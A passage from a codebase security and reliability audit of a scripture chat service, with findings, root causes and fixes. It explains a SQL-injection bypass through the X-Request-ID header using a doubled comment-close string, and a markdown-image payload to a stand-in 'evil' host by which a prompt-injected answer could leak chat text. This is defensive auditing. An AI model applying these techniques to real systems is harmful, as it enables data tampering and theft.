- **[FAILURE SCENARIO]:** Baseline latency floor that makes S5's small box feel smaller.
- **[REFACTOR ACTION]:** Fold hydration into ranking; index refs into a Set before the loop.
- **[STATUS]:** STILL OPEN (partly fixed)

### S8 — Ollama: 5-minute timeout, no breaker, ignored `model_override`
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `api/providers/ollama.py:55` `AsyncClient(timeout=300.0)`, `:66,100` drop `model_override`. Dev-path only.
- **[FAILURE SCENARIO]:** A wedged model holds a slot for 5 min; a "switch model" change silently serves the old model.
- **[REFACTOR ACTION]:** ≤60 s timeout, same breaker, honour or reject `model_override`.
- **[STATUS]:** STILL OPEN

---

## 4. DOCUMENTATION & TEST GAPS

### D8 — CI never runs the pre-push hooks: Bandit, detect-secrets, shellcheck, yamllint, markdownlint, Prettier, hadolint
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Security / Maintainability
- **[THE ROOT CAUSE]:** `.github/workflows/pre-commit.yml:48` runs `pre-commit run --all-files` with **no `--hook-stage pre-push`**, while those hooks are `stages: [pre-push]` in `.pre-commit-config.yaml:84-176`. `pre-commit run --all-files` skips pre-push-staged hooks. `AGENTS.md:425-430` claims the opposite ("they also run in CI on every PR"). The orchestrator reproduced this in a scratch clone: running the pre-push stage surfaced real failures that CI never sees — **detect-secrets** flags two entries in `frontend/src/test/probe-core.test.ts`, **yamllint** fails on several workflows, **markdownlint** fails on several story files. (Bandit and shellcheck happened to pass.) The "Pre-Commit Hooks" check is **required** to merge, so everyone believes the tree was scanned.
- **[FAILURE SCENARIO]:** A contributor or agent without the local pre-push hook lands a secret, a shell bug or a Bandit hit on a public repo; the required check is green. Bandit (the one tool positioned to catch an injection in the hand-built SQL) runs in no CI job at all.
- **[REFACTOR ACTION]:** Add a second CI step `pre-commit run --all-files --hook-stage pre-push`, fix what it surfaces (add `pragma: allowlist secret` to the test fixtures, etc.), correct the AGENTS.md claim and the `make pre-commit` target.
- **[STATUS]:** NEW (introduced with BITB-243's staging split)

### D9 — Only lint checks are required to merge to `main`
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Process / Test coverage
- **[THE ROOT CAUSE]:** The branch ruleset (read via the rules API) requires only `Lint Commit Messages`, `Lint PR Title` and `Pre-Commit Hooks`. No backend, frontend, integration, security, Terraform or scripts test is a required context; path-filtered jobs can't be required directly. One approval is required and deploy is gated on main-tests success (mitigations).
- **[FAILURE SCENARIO]:** A red-test PR merges; main fails, nothing deploys, later fixes queue behind it.
- **[REFACTOR ACTION]:** Add an always-running aggregate `ci-ok` job and require it.
- **[STATUS]:** NEW

### D2 — End-to-end coverage: specs exist, CI runs almost none
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Test coverage
- **[THE ROOT CAUSE]:** Five Playwright specs exist and `webServer` is configured (July D2 improved), but `frontend-e2e.yml:118` runs only `read-aloud.spec.ts` plus the prod smoke; `chat-bottom-bar`, `offline-shell` and `turnstile-ready` run in no workflow, and Frontend E2E is not a required check (BITB-343).
- **[FAILURE SCENARIO]:** The exact integration-seam bugs in this audit (E18, E20) are invisible to CI.
- **[REFACTOR ACTION]:** Run the full spec set; add a mid-stream chat-switch spec and a blocked-storage spec; promote to required.
- **[STATUS]:** STILL OPEN (partly fixed)

### D3 — Android's merge gate is decorative where it matters
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Test coverage / Process
- **[THE ROOT CAUSE]:** Compose UI tests excluded from the gating task (`app/build.gradle.kts:453`) and run `continue-on-error: true` (`android-compose-tests.yml:42`); OWASP CVE scan is cron/dispatch only.
- **[FAILURE SCENARIO]:** A UI regression merges with a red-but-ignored check; a critical CVE ships because the scan that knew gates nothing.
- **[REFACTOR ACTION]:** Quarantine individually-flaky tests, make the tier required with retries; add a PR-blocking CVE check at CVSS ≥ 9.
- **[STATUS]:** STILL OPEN

### D5 — The type checker is excused from the tests (web)
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Test coverage / Maintainability
- **[THE ROOT CAUSE]:** `frontend/tsconfig.json` excludes test files from `tsc --noEmit`; a temporary include surfaces 23 errors (16 in `page.test.tsx`, incl. a duplicate object key at line 62).
- **[FAILURE SCENARIO]:** A signature change keeps "passing" tests that assert the wrong thing until runtime.
- **[REFACTOR ACTION]:** `tsconfig.test.json` that typechecks tests.
- **[STATUS]:** STILL OPEN

### D10 — Audit and repo metrics are generated, then silently discarded
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Maintainability (the audit's own feedback loop)
- **[THE ROOT CAUSE]:** `audit-metrics.yml:76` pushes to main, which branch protection rejects (`GH013`); the fallback `gh pr create … || echo "PR already exists"` (`:86-89`) masks the second failure ("GitHub Actions is not permitted to create or approve pull requests"), so the run is green. 11 orphan `chore/audit-metrics-*` and 6 `chore/repo-metrics-*` branches exist; `report.md` was frozen at 2026-07-05 until this audit. This is the root cause of November's P3.
- **[FAILURE SCENARIO]:** The trend that is supposed to show whether audits are working shows nothing, for five months, while all the plumbing reports success.
- **[REFACTOR ACTION]:** Use a PAT or enable Actions PR creation; let the fallback fail loudly.
- **[STATUS]:** NEW (root cause of Nov P3)

### D11 — iOS privacy manifest under-declares the data the app sends
- **[SEVERITY]:** MEDIUM (HIGH once submitted to the App Store)
- **[RISK PROFILE]:** Compliance
- **[THE ROOT CAUSE]:** `ios/App/VoxQuieta/PrivacyInfo.xcprivacy` declares only Email, Customer Support and Other Diagnostic Data, but the app sends chat text, device region (`ChatViewModel.swift:270-285`), a session id and typed church locations, and feedback stores `user_message`/`assistant_response` server-side. Nothing declares user content or sensitive/religious data. `scripts/test_ios_privacy_manifest.py` pins exactly the three types, so CI locks in the omission.
- **[FAILURE SCENARIO]:** Store privacy labels generated from the manifest are rejected at review, or published false.
- **[REFACTOR ACTION]:** Add the missing types, update the pinned test, record the decision; confirm whether Apple requires in-app consent for third-party AI processing before submission.
- **[STATUS]:** NEW

### D12 — Backlog status is not a usable signal; `AGENTS.md` is too big to stay true
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Maintainability / Process
- **[THE ROOT CAUSE]:** 70 stories `in-progress` + 49 `in-review` (119; 64 with PR numbers) against ~6 open PRs; the WIP limit counts PRs so it can't see this. `AGENTS.md` is ~904 lines / 52 KB and contains the false CI claim D8 names; `docs/MIGRATION_GUIDELINES.md:664,825` recommends `skip_build=true` (which O13 shows is a no-op for images).
- **[FAILURE SCENARIO]:** The Release Gate can't tell open from done; a new session trusts a stale status or a false doc claim.
- **[REFACTOR ACTION]:** One bulk status triage; move opencode-runtime incident notes out of AGENTS.md.
- **[STATUS]:** NEW

### D4 — Untested load-bearing modules
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Test coverage
- **[THE ROOT CAUSE]:** Rate-limiter and session-tracker tests now exist (July D4 improved), but the limiter tests miss the O11 class (unvalidated `session_id` tripping the breaker), and no contract test pins provider exhaustion to the route code.
- **[FAILURE SCENARIO]:** The next silent provider/route contract break ships like E1 did.
- **[REFACTOR ACTION]:** Add the O11 regression and a provider↔route contract test.
- **[STATUS]:** STILL OPEN (partly fixed)

### D6 — `.env.example` vs config defaults
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Operations
- **[THE ROOT CAUSE]:** `api/.env.example:91` still ships `DEBUG=true`; `content_safety_mode` now matches; `validate-env.py` runs non-strict in CI and emits ~17 "not in manifest" warnings (incl. `TURNSTILE_*`, `CONTENT_SAFETY_*`, `SMTP2GO_*`) and reads only the base compose file.
- **[FAILURE SCENARIO]:** An operator copies the example and boots with `DEBUG=true` (uvicorn reload + SQLAlchemy echo of every query, incl. embeddings, at App-Insights prices).
- **[REFACTOR ACTION]:** Generate `.env.example` from the pydantic schema in CI; ship `DEBUG=false`.
- **[STATUS]:** STILL OPEN (partly fixed)

### D7 — Doc rot
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Maintainability
- **[THE ROOT CAUSE]:** `scripts/load_bible.py.backup` and `ChapterModal.test.tsx.backup` still tracked; `docs/WIP/` and `docs/tasks_archive/` persist. (`DEPLOYMENT.md` now describes Azure — July D1 resolved.)
- **[FAILURE SCENARIO]:** Newcomers burn time distinguishing live truth from fossils.
- **[REFACTOR ACTION]:** One deletion PR + pre-commit deny pattern.
- **[STATUS]:** STILL OPEN (partly fixed)

### D13 — Web i18n gaps and wrong plural forms
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Correctness (i18n)
- **[THE ROOT CAUSE]:** English literals in `ChapterModal.tsx:123,177,187` ("Previous"/"Next"/load error) and `ChatIsland.tsx:1349`; ICU plurals use only `=1`/`other`, so Russian/Arabic get wrong forms for 2–4 and 21. Key parity is otherwise complete (395 keys in all 11 files). `hasNextChapter={true}` is hardcoded, so Next past a book's last chapter hits the English error.
- **[FAILURE SCENARIO]:** Non-English users see English chrome at chapter boundaries and grammatically wrong counts.
- **[REFACTOR ACTION]:** Move the literals into `messages/`; use full CUP plural categories.
- **[STATUS]:** NEW

---

## 5. OPERATIONAL / SECURITY RISK

### O10 — Unauthenticated SQL injection via the `X-Request-ID` header
- **[SEVERITY]:** CRITICAL
- **[RISK PROFILE]:** Security
- **[THE ROOT CAUSE]:** `middleware/correlation_id.py:44` takes `X-Request-ID` unvalidated; `scripture/database.py:189` splices it into *every* statement via a **single-pass** strip: `safe_id = request_id.replace("*/", "").replace("\n", " ")`. A single pass means doubled comment-close characters collapse back into `*/` (verified in isolation: `"**//".replace("*/","") == "*/"`), closing the `/* request_id=… */` comment so a data-modifying CTE prefixed to the real statement executes with the original parameters still valid. The regression test `tests/test_db_request_id_comment.py:40` only exercises a single `*/`, so it passes while the bypass works. The app connects as the DB admin login (`deployment/main.tf:126`), and `/api/v1/scripture/books` has no Turnstile or rate limit.
- **[FAILURE SCENARIO]:** Any anonymous caller inserts/updates/deletes rows in any table the app role can reach — rewrite verse text, wipe feedback, reset rate-limit counters — with a plain GET. A9's commit-on-every-GET makes even read paths durable. The backend auditor reproduced row deletion and insertion against a disposable local Postgres. **Unverified compensating control:** Azure's Envoy ingress *may* overwrite a client `X-Request-ID`; the owner check is the harmless `curl -sD- https://api.voxquieta.org/health/live -H 'X-Request-ID: probe-123' | grep -i x-request-id` — if `probe-123` echoes back, treat it as live. Fix regardless (the direct Container Apps address is not behind Cloudflare).
- **[REFACTOR ACTION]:** Stop splicing the header into SQL, or accept only `^[A-Za-z0-9._-]{1,64}$` in the middleware and otherwise generate a UUID; add a `**//` test; give the app a non-admin DB role.
- **[STATUS]:** NEW (latent since BITB-008, 2026-07-25)

### O11 — Any client can fail all chat closed via the rate-limiter breaker
- **[SEVERITY]:** CRITICAL
- **[RISK PROFILE]:** Reliability / Safety
- **[THE ROOT CAUSE]:** `require_rate_limit` (`utils/security.py:205-213`) reads `session_id = body.get("session_id")` from the **raw JSON before validation**, and `PostgresStore.check_and_record` binds it into advisory-lock and upsert SQL. Any DB error increments a breaker shared by all chat traffic (threshold 5, cooldown 30 s); once open it returns `False, "Rate limiter temporarily unavailable"` to everyone (`rate_limiter.py:348-351`). `routes/crisis.py` uses this dependency with **no Turnstile**, and crisis shares `get_rate_limiter()` with chat. Reproduced: a `session_id` of `1`, a NUL-containing string, or 6000 random chars — after 5 attacker requests, another user's crisis lookup *and* `/chat/stream` both returned 429. A failed transaction records no hit, so the attacker is never rate-limited.
- **[FAILURE SCENARIO]:** A few malformed requests every 30 s keep all chat (and the in-stream crisis card) down on a replica, indefinitely and anonymously. A genuine DB stall trips the same breaker.
- **[REFACTOR ACTION]:** Validate `session_id` type/pattern/length in the dependency before the store sees it; count only connectivity errors toward the breaker; give `/crisis-resources` the IP-only limiter.
- **[STATUS]:** NEW (arrived with the S3 Postgres-store fix)

### O12 — DB errors write user text and email addresses into logs
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Privacy / Security
- **[THE ROOT CAUSE]:** The engine (`database.py:127`) does not set `hide_parameters=True`, and errors are logged with the exception in full: `logger.error(f"Scripture search failed: {type(e).__name__}: {e}", exc_info=True)` (`service.py:1480`) and `"error": str(e)` in feedback handlers (`routes/feedback.py:102,182`). Reproduced: a failing contact save produced a log attribute containing the email and the message body, which the OpenTelemetry handler exports to App Insights.
- **[FAILURE SCENARIO]:** During any DB incident (statement timeout, disconnect), chat queries, feedback text and contact emails — religious and mental-health-adjacent data — land in App Insights, bypassing the 30/90-day retention in `feedback/retention.py`.
- **[REFACTOR ACTION]:** `hide_parameters=True`; log exception class + SQLSTATE only, never `str(e)` of a DB error.
- **[STATUS]:** NEW

### O13 — The `skip_build + image_tag` rollback does nothing
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability / Operations
- **[THE ROOT CAUSE]:** `tf-plan`'s `Determine Image Tags` step (`azure-deploy.yml:665-720`) selects images from "built in this run, else currently deployed" and **never reads `inputs.image_tag`**; it plans with those (`:785-789`). The `deploy` job separately verifies `inputs.image_tag` in ACR (`:976-991`) but then applies the saved plan artifact (`terraform apply … tfplan`, `:1238`), which used the current (bad) image. With no infra diff, `has_changes` is false and `deploy` is skipped — green run, stale prod. The summary (`:1599`) prints the requested tag regardless.
- **[FAILURE SCENARIO]:** During an outage the operator dispatches `skip_build=true image_tag=<good sha>`, the run goes green, and the bad image stays live. The only working rollback is the break-glass `az containerapp update` in `deployment/README.md`.
- **[REFACTOR ACTION]:** Resolve `image_tag` in `tf-plan` (one shared script); fail the run if the requested tag is absent from the plan.
- **[STATUS]:** NEW

### O14 — A pushed branch can reach a subscription-wide Azure Contributor credential
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Security
- **[THE ROOT CAUSE]:** The `ARM_*` secrets are **repository** secrets, exposed to every job on non-PR events via the workflow-level env (`azure-deploy.yml:154`: `ARM_CLIENT_SECRET: ${{ github.event_name != 'pull_request' && secrets.ARM_CLIENT_SECRET || '' }}`); the `pr-secrets`/`production` environments gate only the current copy of the file. The SP is scoped to `/subscriptions/<id>` (`deployment/scripts/setup-github-spn.sh:205-211`). The guard `scripts/test_workflow_secret_gates.py` runs only via `scripts-tests.yml`, whose path filter omits `azure-deploy.yml`, so the edit it guards against does not trigger it. Third-party actions are pinned by mutable tag (`dorny/paths-filter@v4`, `release-please-action@v5`, etc.).
- **[FAILURE SCENARIO]:** Anyone (or any agent) with branch-push adds a workflow on a pushed branch that reads `secrets.ARM_*` and gets Contributor on the whole subscription — Terraform state and the DB included. BITB-466/467 already note this is an unproven agent risk.
- **[REFACTOR ACTION]:** OIDC federated credentials bound to `environment:production`; scope the SP to resource groups; drop the workflow-level env; add `.github/workflows/**` to the guard's paths; SHA-pin third-party actions.
- **[STATUS]:** NEW

### O15 — "Every 5 minutes" monitoring runs ~every 7 hours; the drift alarm is mostly red
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Operations / Reliability
- **[THE ROOT CAUSE]:** GitHub `schedule` is best-effort and is the only carrier for `prod-monitor.yml` (`*/5`), `prod-deploy-drift.yml` (`*/15`) and `prod-browser-smoke.yml` (hourly). Measured over the last 100 scheduled runs each (via the Actions API, 20 Nov–24 Dec): monitor **median gap 442 min, max 1,578**; drift median 448 / max 1,492 and **failed 67/100**; browser-smoke median 487. Azure Monitor covers backend preflight and DB/error metrics, but nothing probes the frontend end-to-end (no web test since BITB-372).
- **[FAILURE SCENARIO]:** Chat streaming, search, CORS or the whole frontend breaks and nobody is paged for 7–26 hours; a drift alert that is red 2 runs in 3 is trained to be ignored.
- **[REFACTOR ACTION]:** Move the synthetic probes to an external/Azure scheduler (or have one `workflow_dispatch` them); add a frontend availability probe; alert if the monitor itself hasn't run; make drift ignore approval-gated runs.
- **[STATUS]:** NEW (measured root cause of Nov P4)

### O16 — The seed job recreates the dead 3.4 GB IVFFlat index on production
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Scalability / Cost
- **[THE ROOT CAUSE]:** `scripts/load_bible.py:763` calls `ensure_schema()` *before* the already-loaded check, and it runs `CREATE INDEX IF NOT EXISTS idx_verse_embedding ON verses USING ivfflat …` (`:335-338`). Prod runs this via `azure-deploy.yml:2153` whenever `bible_scripts` changes or on a manual seed. Migration 002 dropped exactly this index and is recorded applied, so it never drops it again. `create_azure_embeddings.py:213`/`create_embeddings.py:219` create a second IVFFlat (`idx_verse_embedding_cosine`).
- **[FAILURE SCENARIO]:** BITB-228 reports `idx_verse_embedding` at 3,397 MB, 0 scans, slated for drop. The next edit to `load_bible.py`/`translations.py`/`init.sql` rebuilds it — a non-concurrent build over ~400k vectors on a B2s, onto an auto-grow disk that never shrinks. BITB-228 does not mention `load_bible`.
- **[REFACTOR ACTION]:** Remove index DDL from `load_bible.py` and both embedding scripts before BITB-228; add a test asserting seed scripts contain no `CREATE INDEX`.
- **[STATUS]:** NEW

### O18 — iOS: sensitive chats are backed up and unprotected beyond the OS default
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Privacy
- **[THE ROOT CAUSE]:** `ConversationStore.swift:29-34` uses a default `ModelConfiguration`; grep found no `isExcludedFromBackup`, `FileProtection` or `fileProtection` anywhere. Android deliberately disables both backup and transfer (`AndroidManifest.xml` `allowBackup="false"`, `data_extraction_rules.xml`) — iOS does not mirror it, and iOS has no "clear all history" (Android has `clearAll`).
- **[FAILURE SCENARIO]:** Confessional and self-harm conversations, with crisis cards, are copied to iCloud/computer backups and restored onto other devices.
- **[REFACTOR ACTION]:** Store in an explicit directory excluded from backup with complete file protection, or record a deliberate decision to differ from Android; add a "clear all history" control and an app-switcher privacy cover.
- **[STATUS]:** NEW

### O3 — Production database on the public internet, thin DR
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Security / Reliability
- **[THE ROOT CAUSE]:** `deployment/main.tf:448` `public_network_access_enabled = true`; `:440-441` 7-day, non-geo-redundant backup; no HA; `:470-475` `AllowAzureServices` 0.0.0.0 rule. CI migrations and seeding now depend on public access, so BITB-005 must move them too.
- **[FAILURE SCENARIO]:** Attack surface is every Azure tenant plus a firewall rule; a region incident or a bad migration found on day 8 loses the data (embeddings cost real money to rebuild). Combined with O10, the public reachability is the difference between "internal bug" and "internet-exploitable".
- **[REFACTOR ACTION]:** Private endpoint + VNet integration (BITB-005); geo-redundant backup; test a restore once. PR #1485 adds runner-IP rules as an interim step.
- **[STATUS]:** STILL OPEN

### O1 — The default compose file is an all-interfaces dev stack with a committed password
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Security / Operations
- **[THE ROOT CAUSE]:** `docker-compose.yml:8,59,119,140` bind `0.0.0.0`; `:122` `POSTGRES_PASSWORD=bible123`; `:57` `ollama:latest` unpinned. Worse variant: `docker-compose.local-prod.yml:16,27,46` binds `0.0.0.0` against the **production DB** and paid LLM keys with `TURNSTILE_ENABLED=false` and `--reload`. (Downgraded from July HIGH: local-run only.)
- **[FAILURE SCENARIO]:** The documented quick start on a laptop on café Wi-Fi exposes Postgres and GPU Ollama to the network with a password that is in this public repo.
- **[REFACTOR ACTION]:** Default compose binds `127.0.0.1`, requires an env file, pins images; all-interfaces behind an explicit `-f` flag.
- **[STATUS]:** STILL OPEN

### O6 — The 2,400-line deploy workflow
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Operations / Maintainability
- **[THE ROOT CAUSE]:** `azure-deploy.yml` is 2,400 lines (72 KB in July, 2,162 in November) with `always()`/result-string gating and inline SP credential assembly in multiple jobs. It now hides a real defect (O13).
- **[FAILURE SCENARIO]:** One mis-set output skips deploy silently; the size is why O13 went unnoticed.
- **[REFACTOR ACTION]:** Split into reusable workflows per concern; explicit `needs` + job-level `if` instead of result-string gating.
- **[STATUS]:** STILL OPEN (worse)

### O7 — Supply-chain seams
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Security
- **[THE ROOT CAUSE]:** Bandit still skips B608 (`.pre-commit-config.yaml:87`) and, per D8, runs in no CI job; Dependabot still ignores all semver-majors (`dependabot.yml:19-21,70-72`) and has **no `gradle` or `bundler` entry**, so Android deps and the fastlane `Gemfile` (which runs with the Play key) get no update PRs; JitPack remains (`android/settings.gradle.kts:26`); images pinned by tag not digest. (Node is now 26 LTS — July improvement.)
- **[FAILURE SCENARIO]:** A security-fix-only major is never proposed; the hand-built SQL has no injection linter looking at it (cf. O10).
- **[REFACTOR ACTION]:** Re-enable B608 with targeted `# nosec`; group majors quarterly instead of ignoring; add gradle+bundler to Dependabot; digest-pin or mirror JitPack.
- **[STATUS]:** STILL OPEN (partly fixed)

### O17 — iOS TestFlight uploads on push to `main` with no test gate
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Release safety
- **[THE ROOT CAUSE]:** `ios-testflight.yml:35-48` triggers on push to `main`; the job has no `needs`/`workflow_run` link to `ios-ci.yml` (they run in parallel). App Store Connect secrets are repository-level.
- **[FAILURE SCENARIO]:** A semantic conflict that compiles but fails unit tests ships to testers; any write-access branch can read the ASC secrets.
- **[REFACTOR ACTION]:** Gate the upload on CI success (or run tests in the upload job); move secrets to a `main`-only Environment.
- **[STATUS]:** NEW

### O19 — The budget alert is silently absent when the email secret is unset
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Operations / Cost
- **[THE ROOT CAUSE]:** `deployment/main.tf:1221` needs `create_budget_alert && length(var.budget_alert_emails) > 0`, but the workflow defaults `TF_VAR_budget_alert_emails` to `'[]'` (`azure-deploy.yml:647`). If `TF_VAR_BUDGET_ALERT_EMAILS` is unset, the budget resource is simply not created and nothing says so.
- **[FAILURE SCENARIO]:** A runaway cost (e.g. the O16 index rebuild, or an O11/S10 abuse spike) runs without the budget alert anyone assumes exists.
- **[REFACTOR ACTION]:** Fail the plan when `create_budget_alert=true` but no emails are configured.
- **[STATUS]:** NEW

### O20 — No response security headers; model output can load remote images (web)
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Security
- **[THE ROOT CAUSE]:** `next.config.js` has no `headers()` and `middleware.ts` is locale-routing only, so there is no CSP, `frame-ancestors` or `nosniff`; `ChatMessage` allows markdown images (`![t](https://evil/p.png?q=…)` rendered a real `<img>` in test). Cloudflare/ingress *may* add headers (unverified).
- **[FAILURE SCENARIO]:** A prompt-injected answer or imported history makes the browser fetch a third-party URL carrying conversation fragments; the site can be framed.
- **[REFACTOR ACTION]:** Add `img` to `disallowedElements`; add a report-only CSP allowing Turnstile and the API origin.
- **[STATUS]:** NEW

### O21 — Migrations/seeding pick "the first Postgres server" in the resource group
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `azure-deploy.yml:1885` and `search-eval-full.yml:266` use `az postgres flexible-server list --query "[0]…"`. The restore runbook creates a second server in the same RG.
- **[FAILURE SCENARIO]:** During a restore/rehearsal, a copy that lists first receives prod migrations while the app uses the old server.
- **[REFACTOR ACTION]:** Query by the Terraform server name, as `db-firewall-cleanup.yml` already does.
- **[STATUS]:** NEW

### O22 — Web accessibility: the core feature is unreachable by keyboard/SR
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Accessibility
- **[THE ROOT CAUSE]:** Verse links are `<span onClick>` with no role/`tabIndex`/key handler (`ChatMessage.tsx` `a` renderer + `highlightText`); streamed replies have no `aria-live`/`role="log"`; the send button is icon-only with no name (`ChatIsland.tsx:1556`); `ChapterModal`/`ChurchFinderModal`/mobile drawer have no `role="dialog"` or focus management.
- **[FAILURE SCENARIO]:** A blind user can send a question but is never told the answer arrived and cannot open a cited verse — the flagship feature.
- **[REFACTOR ACTION]:** `<button>` verse links, a polite live region announced on completion, one shared dialog primitive.
- **[STATUS]:** NEW

### O7-self-harm — Self-harm phrases logged in the keyword fallback
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Privacy
- **[THE ROOT CAUSE]:** `find_self_harm` returns `match.group(0)` (`utils/security.py:2199`) and `content_safety.py` `_full_keyword_fallback` logs it as `pattern` at INFO/WARNING; `church.py:133` logs the typed location at INFO despite the comment.
- **[FAILURE SCENARIO]:** A fragment of a user's crisis disclosure is correlatable by request id in logs.
- **[REFACTOR ACTION]:** Log the matched language + rule id, never the text.
- **[STATUS]:** NEW

### O9 — Monitoring hard-codes
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Operations
- **[THE ROOT CAUSE]:** `prod-monitor.yml:79` hard-coded FQDN fallback; `:379` resolves the Log Analytics workspace as `[0].name`.
- **[FAILURE SCENARIO]:** A second workspace appears and log-scan silently reads the wrong one while passing.
- **[REFACTOR ACTION]:** Resolve by name/tag.
- **[STATUS]:** STILL OPEN

### O23 — Android always-mounted Turnstile WebView has no lifecycle/renderer-death handling
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `TurnstileWebView.kt:94-130` never calls `destroy()` and has no `onRenderProcessGone`; on API 26+ an unhandled renderer death (incl. low-memory kill) takes the app process. Activity recreation (language change) leaves old WebViews holding the old Activity.
- **[FAILURE SCENARIO]:** A low-memory renderer kill crashes the whole app.
- **[REFACTOR ACTION]:** Handle `onRenderProcessGone` by recreating the view; destroy on release.
- **[STATUS]:** NEW

---

## Resolved since the last audit (verified, not assumed)

- **E1 — unreachable 503.** `AllModelsExhaustedError` typed and caught at `routes/chat.py:118,204`. **RESOLVED.**
- **E2 — Turnstile fail-open on any exception.** Breaker added; fails closed after 5 consecutive errors, metered (`utils/turnstile.py:145`). (Residual intermittent fail-open noted under E-series as LOW, not re-counted.) **RESOLVED** as the July finding.
- **E3 — verse click dropped non-Latin digits.** `ChatMessage.tsx:109` uses `normalizeDigits`. **RESOLVED.**
- **E6 — streamed chats untracked.** `track_session` on both routes (`routes/chat.py:115,187`). **RESOLVED.**
- **E7 — boot-anyway on DB failure.** `main.py:256` re-raises. **RESOLVED.**
- **S1 — sync HTTP in async routes.** `email_service.py` uses `AsyncClient`; no sync client on request paths. **RESOLVED.**
- **S2 — public search full-scan.** Shared candidate-pool CTE + FTS; route rate-limited. **RESOLVED.**
- **S3 — in-memory per-process limiter.** Postgres-backed cross-replica store (but see O11 for its new failure mode). **RESOLVED** as the July finding.
- **O2 — content safety off by default.** Default on, `ml_only` (`config.py:448`). **RESOLVED.**
- **O4 — CORS credentials + wildcard + localhost in prod.** Localhost gated on debug, credentials off (`main.py:347-393`). **RESOLVED.**
- **O5 — open telemetry endpoint.** Schema + length cap + IP limit (`main.py:564`). **RESOLVED.**
- **D1 — stale deployment doc.** `DEPLOYMENT.md` describes Azure. **RESOLVED.**
- **A7 — circular import with load-order contract.** `versePatterns.ts:19` imports the generated map, not `verseExtraction`. **RESOLVED.**
- **Nov R1/R2/R3 — spoofable client IP / forwarded `/health` bypass.** `client_ip.py:81-131` + `local_only.py:63`. **RESOLVED.**
- **Nov R4/R6/R10 — unbounded chat history / body / feedback.** Role Literal + trimming + body-size middleware + bounded models. **RESOLVED.**
- **Nov S1/S2 — Arabic 503 / Hindi share image.** Static `public/og/*.png` render correctly. **RESOLVED** (not re-checked live).
- **Nov S5/S6/S7/S10/S11 — SEO on-page.** One h1, distinct title/description, `/tester` noindex, `og:locale` full, PNG logo. **RESOLVED.**
- **Nov P1 — stale roadmap.** `ROADMAP.md` updated 2026-11-27. **RESOLVED.**
- **Nov P2 — 7.6k-line backlog.** `BACKLOG.md` is a 50-line stub (but status hygiene is D12). **RESOLVED.**

---

## Closing verdict

The July verdict was "excellent at the second implementation, negligent about the first abstraction." Six months and 628 commits later the team has paid down much of the *security* debt that verdict implied — and re-created the same shape one layer up, where it is now more dangerous because the new plumbing is load-bearing. The tracing comment is an injection vector. The cross-replica limiter is a remote kill-switch. Four clients share one chat state machine and each loses the in-flight turn a different way. The safety nets added to catch all of this (CI hooks, rollback, monitors, the audit trend itself) each report green while not working.

The good news is unchanged: almost none of this needs a rewrite. O10 is input validation. O11 is validating one field before the breaker. D8 is one CI line. O13 is reading an input that is already verified ten lines away. E14/E18/E19 are one shared fix — give messages stable ids and abort the stream on navigation — which also happens to be the first cut of the A2/A3 monolith split the team has deferred twice. The two genuinely expensive items (A1 unify the parser via the already-built `citations` path; split the monoliths) are, as before, exactly where the recurring tax is paid.

*Next audit: run `/risk-audit`. Diff against this report. A1, A2, A3, S5, S6, O3, O6, O7, D3, D5 are now STILL OPEN across three consecutive reports — per the playbook escalation rule, the next report should name an owner and a decision for each, not re-list them.*
